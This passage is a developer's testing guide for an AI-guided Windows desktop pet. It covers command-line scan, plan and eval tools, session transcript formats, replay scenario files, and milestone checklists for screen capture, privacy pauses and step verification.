- [ ] `Pet.ScanCli --screen --out frames\redact --delay 5 --redact` (move the terminal aside): compare `frame.png` and
      `frame-redacted.png`.

Auto-pause:

- [ ] During a session, click into a password field (a browser login form, or the Windows sign-in prompt of an app):
      the session pauses with "Paused: a password field is in front"; the indicator shows Paused and the ring
      disappears. Resume with the field still focused pauses again at the next look.
- [ ] During a session, bring an excluded app to the front (KeePass, or a Notepad file named `password.txt`): "Paused:
      an excluded app is in front".
- [ ] A UAC prompt still behaves as in M4 (no capture, resumes on the next foreground change).

Hotkeys:

- [ ] Ctrl+Alt+P shows the pet and puts the caret in the bubble from any app; pressed again while the bubble has
      focus, it hides the pet (and pauses a session). Ctrl+Alt+Space pauses / resumes; Ctrl+Alt+Esc stops. Esc closes
      the bubble.
- [ ] Settings â†’ Hotkeys: record a new chord (pressing the current one while recording does not trigger it); Clear
      removes it; a chord used by another app reports "already used by another app"; two actions with the same chord
      report the duplicate.

Settings window and pet:

- [ ] Opens from the pet menu, the tray menu and `/settings`; a second request brings the open window forward.
- [ ] Pet size S / M / L resizes the pet at once (mini placement stays half size); speed changes the glide; preferring
      Left or Right moves the pet to that side when both fit; always-on-top off lets other windows cover the pet and
      bubble (the capture pill stays on top).
- [ ] Exclusion list edits apply at the next look; "Restore suggestions" brings the defaults back.
- [ ] Advanced: scan limits apply after the current session ends; long edge 800 makes audit `imageBytes` smaller.
- [ ] Default scope "Ask every time" asks Screen / Pick window / Draw region before a task.
- [ ] `/privacy` prints the state and matches `Pet.ScanCli --privacy`.
- [ ] The consent and settings windows never appear in saved frames.

## M4: resilience

M4 hardens what M3 deferred and adds the perception fallbacks: local OCR, elevated-window and secure-desktop
detection, DXGI desktop duplication with a GDI fallback and dirty-rectangle change detection, the two-image trick
before clarifying, dialog close-ups, text-density placement, the real scroll bar, the scope-widening question and a
`/task` prefix. Only the offline eval below has been run by the code author; everything live is unverified until the
checklist is worked through.

### The artifact: `Pet.EvalCli` (offline, no windows)

```
dotnet run --project tools/Pet.EvalCli -- --out %TEMP%\aihelper-eval
dotnet run --project tools/Pet.EvalCli -- --only wallpaper-offroute --out %TEMP%\aihelper-eval
```

It runs every folder under `tests/scenarios` that has a `scenario.json` (found upward from the working directory,
or `--scenarios <folder>`). Per call, the **replay provider** answers from that folder's `step-N.json` /
`verify-N.json` (no network, no capture, no window), then the engine's own `TargetResolver` resolves the target on
the recorded screen (one "rescan" of the same screen when an id is missing), an ambiguous result goes to
`ResolveAmbiguityAsync` once before it counts as a question (as the engine does), the `PlacementSolver` places a
nominal pet (128 DIPs, starting bottom-right of the work area) and the step's deterministic checks run on the screen
after it. It writes `eval-report.json` (every call: status, resolution, how, confidence, pointed and expected rects,
hit, placement, checks, verify outcome) and `eval-summary.md`, and prints the summary. Exit code 1 when a call
errored (a broken scenario file).

| Metric | Meaning |
|---|---|
| Target accuracy | the pointed rectangle's centre lies in the expected rect (an `expected.element` uses that element's rect); where `expected.clarify` is true, the pet asked |
| Clarify rate | calls where the pet asked: the model's `clarify`, or chips after the resolver was unsure and the model did not pick a candidate with confidence â‰¥ 0.6 |
| Placement validity | the pet covers neither the target nor a likely-next control and stays inside the work area |
| Checks passed | the step's `expected.checks` all pass on the `after` screen (a planned failure, such as the off-route step, shows here) |
| Verify outcomes | a verify call's outcome equals `expected.outcome` |

`--provider Anthropic` sends each call's frame to Anthropic instead of replaying: it needs `frame` files in the
scenarios and spends API credit, so only run it when you mean to score a prompt change.

Scenario format (`scenario.json`):

```json
{
  "task": "Help me change my wallpaper",
  "scope": "Screen",
  "description": "What it exercises",
  "steps": [
    { "call": "plan", "screen": "screen-desktop.json", "answer": "step-1.json", "after": "screen-start.json",
      "expected": { "element": "e7a00001", "text": "Start" } },
    { "call": "verify", "screen": "screen-colors.json", "answer": "verify-4.json", "trigger": "screen changed",
      "expected": { "outcome": "off_route", "element": "e7a00314" } },
    { "call": "plan", "screen": "screen-personalization.json", "answer": "step-5.json",
      "expected": { "text": "Background", "clarify": true } }
  ]
}
```

The replay numbering follows the engine: a plan call with N completed steps replays `step-<N+1>.json`, a verify call
`verify-<N+1>.json`; verified adds the step to the history, off_route makes the model's next step the one in
progress, not_yet and error_dialog leave the shown step in progress. Screen models are `ScreenModel` JSON (as in
`model-*.json`), optionally with `"ocr"` lines. Frames are optional and must be synthetic or hand-made: never commit a
real capture of your screen.

**Turn a real run into a scenario.** With "Save debug frames" on, run a task in the app (any provider). Each model
call leaves `request-*.json`, `response-*.json`, `model-*.json` and `frame-*.jpg` in `%LOCALAPPDATA%\aihelper\frames`.
Then:

```
dotnet run --project tools/Pet.EvalCli -- record --name my-task
dotnet run --project tools/Pet.EvalCli -- record --name my-task --since 20261024-104200-000 --frames
```

It takes the last task's run (or everything from `--since`), writes `step-N.json` / `verify-N.json` in the replay
numbering, `screen-N.json` / `screen-vN.json`, and a `scenario.json` whose `expected` entries are what the resolver
found at recording time (marked `"source": "resolver at recording time, review me"`). Review those (fix a rect, or
set `"clarify": true`), then run the eval. A step planned again for the same history (Back, "It's not there") replaces
the earlier one. `--frames` copies the real captures for a live-provider eval: keep those folders out of git (or
under the ignored `frames\`), and note that `screen-*.json` may hold OCR text and window titles from your screen.

### New transcript entries

| kind | data | what to look for |
|---|---|---|
| `capture` | backend (`DXGI` / `GDI`), reason | which capture served the session; a switch with its reason (RDP, lost duplication) |
| `screen-unavailable`, `screen-back` | during, message / resume | secure desktop or black capture, then the next foreground change picking up |
| `notice` | kind `elevated`, window, process | the once-per-session elevated-window note |
| `clarify-model` | candidates, crop rect, chosen, confidence, modelMs | the two-image call before chips; `chosen` null means chips were shown |
| `dialog-closeup` | window, area | a verification that sent the dialog's close-up instead of the full frame |
| `scroll-hint` | label, rect, via (`scroll bar`, `container edge`, `window edge`) | where the scroll ring went |
| `scope-question`, `scope-answer` | question, kind, include | the scope widening question and the answer |
| `*-error` (`clarify-model-error`, `dialog-closeup-error`, `scroll-target-error`) | message | a fallback was taken; the session carried on |

### M4 checklist (Pet.App)

Run `dotnet run --project src/Pet.App` with "Save debug frames" on and keep each transcript. Plan section 9.2's
per-workflow checklist applies to every workflow and variant below: points to the correct control at every step;
reacts after each click (verified or re-planned within budget); a moved / resized window is followed without a model
call; an unexpected menu or dialog is handled; clicking something else is recovered; Pause stops capture at once;
the pet never covers the target or the obvious next control; excluded windows are black in saved frames; 100 %,
150 % and 200 % DPI.

1. **Change wallpaper** (Start â†’ Settings â†’ Personalization â†’ Background â†’ pick an image).
   - [ ] Variant: Settings already open (the first step is Personalization, not Start).
   - [ ] Variant: desktop right-click â†’ Personalize (a context menu; `menu opened` advances it).
   - [ ] Variant: the Settings window on another part of the screen (and moved mid-step: `target-moved`, no `plan`).
   - [ ] Off route: open Colors instead of Background: `verify` off_route, the card says you went another way, the
         next step points back without a `plan` line (compare with the `wallpaper-offroute` eval scenario).
   - [ ] On the Background page the step to pick a picture is found even though "Recent images" is only text
         (`step` with a target near the first picture; `text_present "Recent images"` passes in `checks`).
   - [ ] The pet does not sit on the page's paragraph text when an empty area is equally close (density rule).
2. **Create a folder** (desktop right-click â†’ New â†’ Folder, and in Explorer via the New button).
   - [ ] Variant: on the desktop and in Explorer.
   - [ ] Variant: the Explorer window moved mid-task: pet and ring follow without a model call.
   - [ ] Variant: you name the folder before being told: the next verification skips ahead.
   - [ ] An unexpected dialog (for example "replace or skip" or a permission prompt): the verification sends the
         dialog's close-up (`dialog-closeup`), the card explains it and points at the safe choice; afterwards the
         interrupted step comes back.
3. **Find a browser setting** (Edge or Chrome â†’ â‹¯ â†’ Settings â†’ search "default browser" or "clear browsing data").
   - [ ] Variant: browser maximized and small.
   - [ ] Variant: a notification pops up mid-task: it does not advance the step (`waiting`).
   - [ ] Scrolled target: scroll the settings page so the target leaves the view: "Scroll down until you see â€¦"
         with the ring on the page's scroll bar (`scroll-hint` via `scroll bar`, or `container edge`); scrolling back
         restores the pointer.
   - [ ] **Chromium page**: on a page whose tree stays empty, targets still resolve from OCR (`how` starts with
         `ocr`) or the model's point. If the tree never fills, start the browser with
         `--force-renderer-accessibility` and compare.

Resilience items (any workflow):

- [ ] **Low-confidence clarification**: when two controls share a label (or the model is unsure), the transcript
      shows `clarify-model` with a `crop` rect before any chips; when the model picks one at â‰¥ 0.6 the pet points
      without asking; with the Replay provider chips always appear.
- [ ] **Elevated window**: open Task Manager (it runs elevated) or an app via "Run as administrator" and ask for help
      in it. The step card says once "That window runs as administrator, so I can only see its pixels; my pointing
      may be less exact." (`notice`); `model-*.json` shows `"uiaUnavailable": true, "uiaReason": "elevated"` and no
      elements for it; targets there are points.
- [ ] **UAC prompt**: start a step that triggers a UAC prompt (for example "Run as administrator"). While the prompt is
      up the pet says "I can't see the screen while that prompt is open. Finish it and I'll continue." if it tried to
      look (`screen-unavailable`); after you answer the prompt it continues by itself (`screen-back`). No frame of the
      secure desktop is saved.
- [ ] **RDP / DXGI fallback**: in a Remote Desktop session (or with a GPU without duplication) the transcript's
      `capture` entry says `GDI` with the reason; on a normal desktop it says `DXGI`. Locking the screen (Win+L)
      mid-session and unlocking: capture keeps working (a `capture` switch with a reason may appear).
- [ ] **Change detection with DXGI**: a blinking caret or a spinner on the page does not trigger verifications while
      waiting; opening a menu does.
- [ ] **Scope widening**: pick a window (Notepad) and ask for something that opens another app's window (or click
      another app while a step is shown): "A new window opened â€” include it?" with Include / Ignore. Include switches
      the scope toggle to Screen for the rest of the session and the step is checked again; Ignore keeps the step and
      that window does not ask again. With a drawn region, ask for something outside it: "What you need may be outside
      the area I'm watching â€” include the whole screen?".
- [ ] **New-task prefix**: while a step is shown, type `/task open Notepad`: a new session starts. Type
      `help me turn on dark mode`: "Start a new task?" with Yes / Add as note; Yes starts it, Add as note sends it to
      the current step as before. Other text is still a note on the step.
- [ ] **OCR without a language pack**: with no OCR language installed, sessions still work (`text_present` checks are
      unknown and go to the model; no OCR fallback targets).

## M3: the loop

M3 is the first milestone that runs on its own: after the pet points, it notices the user's click (WinEvent hooks and
a local change detector), checks the step (deterministic checks first, then at most one model call) and moves on
without Done. Nothing in this section has been run by the code author; the checks below are how to verify it.

### The artifacts

**Session transcript.** Turn on "Save debug frames" (pet or tray menu). Every guidance session then writes
`%LOCALAPPDATA%\aihelper\sessions\<yyyyMMdd-HHmmss>.jsonl` ("Open sessions folder" in the menu). One JSON object per
line: `{"t": "<ISO time>", "ms": <since the session started>, "kind": "...", "data": {...}}`. No images, no API key,
no edit-box values; excluded windows appear without titles. How to read it:

| kind | data | what to look for |
|---|---|---|
| `session` | task, provider | one per Ask |
| `state` | from, to | the loop: Planning â†’ Locating â†’ Moving â†’ Waiting â†’ Verifying â†’ Planning â€¦ |
| `plan` | status, instruction, checks, modelMs | planning latency; steps with zero checks always need the model to verify |
| `step` | instruction, action, target rect, element id, window, check types, dialog | the rect the ring was drawn on |
| `event` | kind, hwnd, title, process (or fraction for `screen changed`) | what the user did; moves appear only for the target's window |
| `verify-start` | trigger, pixels, force | the debounced trigger list (for example `menu opened, foreground changed`) |
| `sample` | n, ms, checks summary, changed, settled | the burst: at most every 300 ms, at most 5 s |
| `checks` | trigger, allPassed, results (type, outcome, detail) | why the step was or was not verified without the model |
| `verify` | outcome, explanation, next, modelMs | the model's verdict (only when checks were not enough and the screen changed) |
| `verified` | how (`checks`, `model`, `done`), instruction | each finished step |
| `waiting` | reason | back to Waiting without advancing (`the screen did not change`, `not yet`, budget reasons) |
| `target-moved`, `scroll-hint`, `target-lost`, `restored`, `resume` | rects, labels | window moved / target scrolled away / vanished / minimized window restored |
| `nudge`, `clarify`, `confused`, `complete` | text | the rest of the session |

Budgets to check against plan section 5.5: from the `event` that ends a step to `verified` â‰¤ 2.5 s with
`how: checks`, â‰¤ 6 s with `how: model`; at most one `verify` per step in a normal run.

**`Pet.PlanCli --verify`.** Evaluates one step's expected checks against the current screen, with the same
`CheckEvaluator` the engine uses, and optionally asks the model for its verdict:

```
dotnet run --project tools/Pet.PlanCli -- --verify tests/scenarios/wallpaper-replay/step-3.json --delay 5
dotnet run --project tools/Pet.PlanCli -- --verify frames\plan-wallpaper\response.json --model --task "change my wallpaper" --delay 5
```

It writes `verify.json` (each check's outcome and detail, `allPassed`, the screen fingerprint and, with `--model`, the
outcome / explanation / next step and model time), `model.json`, `frame.jpg` and, with `--model`, `verify-request.json`
(the exact verify text context). Without `--model` nothing leaves the machine; with the Anthropic provider and
`--model` one frame is sent. A good habit: plan a step (`Pet.PlanCli --task â€¦`), do it by hand, then run `--verify`
on its `response.json`: the checks should pass; run it again on the unchanged starting screen: they should fail.

**Replay.** `"Provider": "Replay"` walks `wallpaper-replay` against the live screen offline; steps whose checks fail
or are unknown (step 4's `text_present`, step 5 has none) are verified by `verify-<N>.json`.

### Pause test (plan section 5.1 invariant)

After Pause no capture, no hash sample and no hook callback is processed:

- [ ] With frames on, start a session and wait until "Watching Â· Local". Pause (bubble, menu, indicator or Hide). The
      indicator shows "Paused" at once. Move and click windows, open menus, change the wallpaper: the transcript gains
      only the `state` line to Paused and nothing after it until Resume.
- [ ] Pause during "Checkingâ€¦" (a verification burst) and during "Thinkingâ€¦": no further `sample`, `verify` or `plan`
      lines; the frames folder gains nothing. Resume shows the same step and checks it once ("resumed after a pause").
- [ ] Stop and Hide behave the same; after Stop the indicator disappears.

### M3 checklist (Pet.App, whole-screen scope)

Run `dotnet run --project src/Pet.App` with frames on. For each workflow keep the transcript; it is the evidence.

Indicator and calm presence (all workflows):

- [ ] "Reading screen Â· Cloud (Anthropic)" (or "Â· Local (Replay)") only while Thinking, Finding or Checking;
      "Watching Â· Local" while the step waits for you; "Paused" when paused.
- [ ] The pet does not move while you read or act; it moves only for a new target or when the target's window moves.
- [ ] A verified step flashes Celebrate and "Nice, that's done" (or the model's line) above the next step.
- [ ] After 20 s without doing anything: "Still with me? â€¦" and the transcript shows `nudge`; no `sample` lines follow
      until you do something.

1. **Change wallpaper** (Start â†’ Settings â†’ Personalization â†’ Background â†’ pick an image). Variants: Settings already
   open; desktop right-click â†’ Personalize; Settings window on another part of the screen.
   - [ ] Points to the correct control at every step.
   - [ ] Reacts after each click without Done (verified or re-planned within budget): opening Start, Settings,
         Personalization and Background each produce `verified` (mostly `how: checks`); picking an image is verified
         from the screen change (`screen changed` â†’ `verify`).
   - [ ] Handles a moved / resized window: drag Settings while the ring is on Personalization: the pet and ring follow
         (`target-moved`), no `plan` or `verify` line.
   - [ ] Handles an unexpected menu / dialog: right-click the desktop mid-task; the pet reacts (`verify` not_yet or
         error_dialog with a pointer to the safe choice) and returns to the step afterwards.
   - [ ] Recovers when you click something else: open Colors instead of Background; the card says you went another way
         and points from there (`verify` off_route, then `step` without a `plan`).
   - [ ] Stops capturing immediately on Pause (see the Pause test).
   - [ ] Never covers the target or the obvious next control.
   - [ ] Excluded windows are black in saved debug frames (`frame-*-verify.jpg` too).
   - [ ] Works at 100 %, 150 % and 200 % DPI.
   - [ ] Minimize Settings while it is pointed at: Confused "The window was minimizedâ€¦"; restore it: the step comes back
         by itself (`restored`).
2. **Create a folder** (desktop right-click â†’ New â†’ Folder, and in Explorer via New). Variants: Explorer window moved
   mid-task; you name the folder before being told.
   - [ ] Points to the correct control at every step; the context menu and the New submenu each advance on their own
         (`menu opened` triggers).
   - [ ] Reacts after each click without Done; typing the name and pressing Enter is verified (`value_equals` or the
         model).
   - [ ] Moving the Explorer window mid-task: pet and ring follow without a model call.
   - [ ] An unexpected menu / dialog, clicking something else, Pause, covering, exclusions and DPI as in workflow 1.
   - [ ] Naming the folder before being told: the next verification sees it and skips ahead (verified or off_route).
3. **Find a browser setting** (Edge or Chrome â†’ â‹¯ â†’ Settings â†’ search "default browser" or "clear browsing data").
   Variants: browser maximized vs. small; a notification pops up mid-task.
   - [ ] Points to the correct control at every step (Chromium may need a second scan to expose its tree).
   - [ ] Reacts after each click without Done; a scrolled-away target shows "Scroll until you see â€¦" with the ring on
         the window's right edge (`scroll-hint`), and scrolling it back into view restores the pointer.
   - [ ] A notification mid-task does not advance the step (`waiting` with `the screen did not change` or `not yet`).
   - [ ] Moved window, unexpected dialog, clicking something else, Pause, covering, exclusions and DPI as in workflow 1.

Typing while a step is shown now goes to the pet as what you say about the step (it verifies with the model); M4 adds
`/task <text>` (and a confirm chip for "help me â€¦") to ask for something else without Stop.

## M2: Pet.PlanCli (the E2E artifact)

`Pet.PlanCli` runs one step of the guidance loop without the WPF shell: one observation through a one-shot
`CaptureGate` permit (destination "Cloud (Anthropic)" or "Local (Replay)"), one `PlanNextStepAsync`, the
`TargetResolver` (with the engine's single rescan for a missing element id) and the `PlacementSolver` with the app's
nominal sizes (128-DIP pet starting bottom-right, 300 Ã— 260-DIP bubble, 12â€“24-DIP gap). It writes to `--out`:

- `request.json` â€” provider, task, history, scope, locale, image size and the exact packed text context (no image
  bytes, no key; the system prompt is `docs/PROMPTS.md#prompt:system`),
- `response.json` â€” the validated step,
- `resolved.json` â€” resolution kind (found / ambiguous / missing / none), target rect, how it was found, confidence,
  candidates or likely-next siblings, model time, and the chosen placement (pet rect, side, mini, bubble fits),
- `model.json` â€” the filtered screen model, `frame.jpg` â€” the JPEG the model saw.

It captures your screen and, with the Anthropic provider, **sends one frame to Anthropic and spends API credit**, so
run it only when you mean to. Write into the git-ignored `frames\` folder (the default) or outside the repo.

```
dotnet run --project tools/Pet.PlanCli -- --task "change my wallpaper" --provider Replay
dotnet run --project tools/Pet.PlanCli -- --task "change my wallpaper" --provider Replay --history "Done: Click Start" --delay 5
dotnet run --project tools/Pet.PlanCli -- --task "change my wallpaper" --delay 5 --out frames\plan-wallpaper
dotnet run --project tools/Pet.PlanCli -- --task "turn on word wrap" --scope window:Notepad
```

What to check in the artifact:

- `resolved.json` target rect lines up with the control in `frame.jpg` (the frame starts at `area[0], area[1]` of
  `model.json` and is scaled to `request.json` image size).
- The placement's pet rect does not intersect the target or any likely-next rect and stays inside the work area.
- With `--provider Replay` and `--history` repeated 0â€“4 times on the matching screen (desktop, Start open, Settings
  open, Personalization open, Background open), the targets are Start, Settings, Personalization, Background and
  Recent images; a fifth history line yields `complete`.
- A live run's `request.json` text stays around the budget (foreground window first; "omitted" counts cut elements).

## M2 manual checklist (Pet.App)

Run `dotnet run --project src/Pet.App`. For the live model set `ANTHROPIC_API_KEY` first; for the offline loop set
`"Provider": "Replay"` in `%LOCALAPPDATA%\aihelper\config.json`. The capture indicator, ring and pet must agree.

- [ ] Without a key (and Provider Anthropic) a task gets the "set ANTHROPIC_API_KEY" reply and the indicator never
      shows "Reading screen".
- [ ] First task with Anthropic shows the consent notice; Cancel sends nothing; Continue starts the session and is
      not asked again (`CloudConsent.Anthropic` in config.json).
- [ ] "Change my wallpaper" from the desktop: the pet thinks, glides (400â€“700 ms, click-through while moving) and
      lands beside **Start** without covering it or the Search/Task View buttons; the ring hugs Start with a 6 px gap
      and soft glow, the arrow runs from the pet's hand to the ring edge; the step card shows the instruction, a
      "Click" badge, the expected result, why (tooltip) and "step 1 of ~4".
- [ ] Open Start, press **Done**: the pet moves beside **Settings**. Open Settings, Done: beside **Personalization**.
      Done: beside **Background**. Done: beside **Recent images**. Done: the pet celebrates, says it is done and glides
      home. (Since M3 the same happens without pressing Done.)
- [ ] **It's not there** (optionally with a note typed in the input) re-plans from a fresh screen; **Skip** advances;
      **Back** asks for the previous step.
- [ ] A low-confidence or ambiguous target shows chips instead of pointing; clicking a chip points at it at once;
      typing an answer re-plans.
- [ ] **Pause** (bubble, menu or clicking the indicator) during Thinking cancels the call, clears the ring and shows
      "Paused" in the indicator; Resume in Waiting shows the same step again.
- [ ] Indicator text: "Reading screen Â· Cloud (Anthropic)" (or "Â· Local (Replay)") only while thinking, locating or
      checking, "Watching Â· Local" while waiting for you (M3).
- [ ] Drag the pet while it points: the pointing pose stops, the ring stays.
- [ ] A target in a screen corner makes the pet go mini or sit diagonally, never on the target.
- [ ] Ring and pet alignment at **100 %, 150 % and 200 %** scaling (Settings window on the primary monitor).
- [ ] Replay provider walks the whole scenario with the network disabled (airplane mode).
- [ ] With "Save debug frames" on, each step adds `frame-*.jpg`, `model-*.json`, `request-*.json` and
      `response-*.json`; "Delete all frames" removes them.
- [ ] `/scan` still works during and outside a session.

The M1 checklist below still applies.

## M1: Pet.ScanCli (the E2E artifact)

`Pet.ScanCli` runs the whole M1 pipeline once â€” top-level enumeration, tiered UI Automation scan, scope and
exclusion filtering, GDI capture, blackout â€” through a one-shot `CaptureGate` permit, and writes:

- `model.json` â€” the filtered screen model (indented; the summary reports the compact size),
- `frame.png` â€” the captured scope area after blackout,
- `summary.txt` â€” one line: scope, window and element counts, scan and capture ms, JSON bytes, excluded and
  redacted counts, timed-out / truncated / UIA-unavailable windows, frame size.

It captures your screen, so run it only when you mean to. Write into the git-ignored `frames\` folder (or
outside the repo); captured frames must never be committed.

```
dotnet run --project tools/Pet.ScanCli -- --screen --out frames\scan-screen
dotnet run --project tools/Pet.ScanCli -- --window "Settings" --out frames\scan-settings
dotnet run --project tools/Pet.ScanCli -- --region 0,0,1280,720 --out frames\scan-region
dotnet run --project tools/Pet.ScanCli -- --screen --delay 5 --out frames\scan-menu   # open a context menu meanwhile
```

What to check in the artifact:

- `frame.png` and the rectangles in `model.json` line up (open the PNG and compare a few element rects; both are
  physical pixels relative to the screen, the frame starts at `area[0], area[1]`).
- Excluded windows are black in `frame.png` and absent from `model.json`; the pet's windows never appear.
- `scanMs` stays around the plan budget (â‰¤ 600 ms for a typical screen); windows marked `timedOut`,
  `truncated` or `uiaUnavailable` are expected only for hung, very large or elevated apps.
- Running it twice on an unchanged screen gives the same element `id`s.

## M1 manual checklist (Pet.App)

Run `dotnet run --project src/Pet.App`. Debug tools live in the pet's right-click menu and the tray menu:
"Scan now (debug)", "Debug overlay", "Save debug frames". In the bubble, `/scan` scans now and `/scan 5` waits
five seconds first (time to open a menu).

Debug overlay accuracy â€” scan each and check that element rectangles sit on the real controls, the labels are
sensible, the foreground window has the orange outline, and the legend is readable:

- [ ] Settings (Personalization page)
- [ ] File Explorer (a folder with files; ribbon / command bar)
- [ ] Edge (a normal page; first scan after launch may need a second try while Chromium builds its tree)
- [ ] Start menu (`/scan 3`, then open Start)
- [ ] A context menu (`/scan 3`, then right-click the desktop or a file)
- [ ] Move a scanned window: its outline and elements follow; close it: they vanish.

Scope:

- [ ] The bubble shows "Watching [Screen â–¾]"; the menu offers Screen / Pick windowâ€¦ / Draw regionâ€¦.
- [ ] Pick window: the screen dims, the window under the cursor is highlighted with its title, click selects,
      Esc and right-click cancel; the toggle then reads "Window: <title>". A scan only covers that window, and a
      window overlapping it is black in the saved frame.
- [ ] Draw region: drag shows a live size readout; release or Enter commits; Esc / right-click cancel;
      anything under 32 Ã— 32 px is refused. A scan only covers the region.
- [ ] Closing a picked window and scanning resets the scope to Screen with a message.

Privacy:

- [ ] The indicator shows "Reading screen Â· Local (debug scan)" only while a scan runs (not during the
      `/scan N` countdown) and disappears afterwards when no session is active.
- [ ] Pause, Stop, Hide, or clicking the indicator during `/scan 5` or a running scan cancels it ("Scan
      cancelled") and clears the overlay.
- [ ] With "Save debug frames" off, `%LOCALAPPDATA%\aihelper\frames` gains nothing. Turn it on: each scan adds
      `frame-*.png` and `model-*.json`; "Open frames folder" and "Delete all frames" appear and work.
- [ ] Exclusion blackout: open a window whose title contains "password" (e.g. a Notepad file named
      `password.txt`), scan with frames on: it is black in the PNG and missing from the JSON.
- [ ] The pet, bubble and indicator never appear in saved frames.

DPI:

- [ ] Repeat a Settings scan and both pickers at 100 %, 150 % and 200 % scaling: rectangles stay aligned.

The M0 checklist below still applies.

## M0 manual checks

M0 is verified by `dotnet build DesktopPet.sln` (zero warnings, warnings are errors) plus a manual run
(`dotnet run --project src/Pet.App`). Window flags chosen in M0:

| Window | Activation | Notes |
|---|---|---|
| Pet | `WS_EX_NOACTIVATE` + `WS_EX_TOOLWINDOW` | Clicking or dragging never takes focus from the user's app. Its context menu works with the mouse; keyboard navigation of that menu is not expected. |
| Chat bubble | activates | Needs focus for typing; opened by a click on the pet, so the process is allowed to take the foreground. |
| Capture indicator | `WS_EX_NOACTIVATE` + `WS_EX_TOOLWINDOW` | Click pauses without stealing focus. |
| Debug overlay (M1) | `WS_EX_TRANSPARENT` + `WS_EX_NOACTIVATE` + `WS_EX_TOOLWINDOW` | Full monitor, click-through. |
| Picker overlay (M1) | activates, `WS_EX_TOOLWINDOW` | Full monitor, takes mouse and keyboard until a pick or cancel. |

All of them use `WDA_EXCLUDEFROMCAPTURE` only when Settings â†’ Privacy â†’ "Hide the pet from screenshots and screen
recordings" is on (off by default); see "Settings" below for the screenshot check.

Checklist:

- [ ] Pet appears bottom-right of the primary work area on first run; drag it, quit, relaunch: it returns to the drop spot (clamped on-screen).
- [ ] Left click toggles the bubble; bubble flips left/above near screen edges and follows the pet while dragging.
- [ ] Typing and Enter (or Send) starts a guidance session (M2 checklist above replaces the M0 "not connected" reply).
- [ ] Pause (menu, bubble, or clicking the indicator) shows "Paused" and the sleeping pose; Stop hides the indicator and returns to Idle.
- [ ] Hide collapses to the tray; tray "Show pet" or a left click on the tray icon brings it back.
- [ ] Click-through: clicks pass through the pet; holding Ctrl allows drag and right-click.
- [ ] A full-screen video or game on the pet's monitor hides the pet; it returns afterwards.
- [ ] A second launch does not start another pet and shows the existing one.
- [ ] Works at 100 %, 150 % and 200 % scaling.
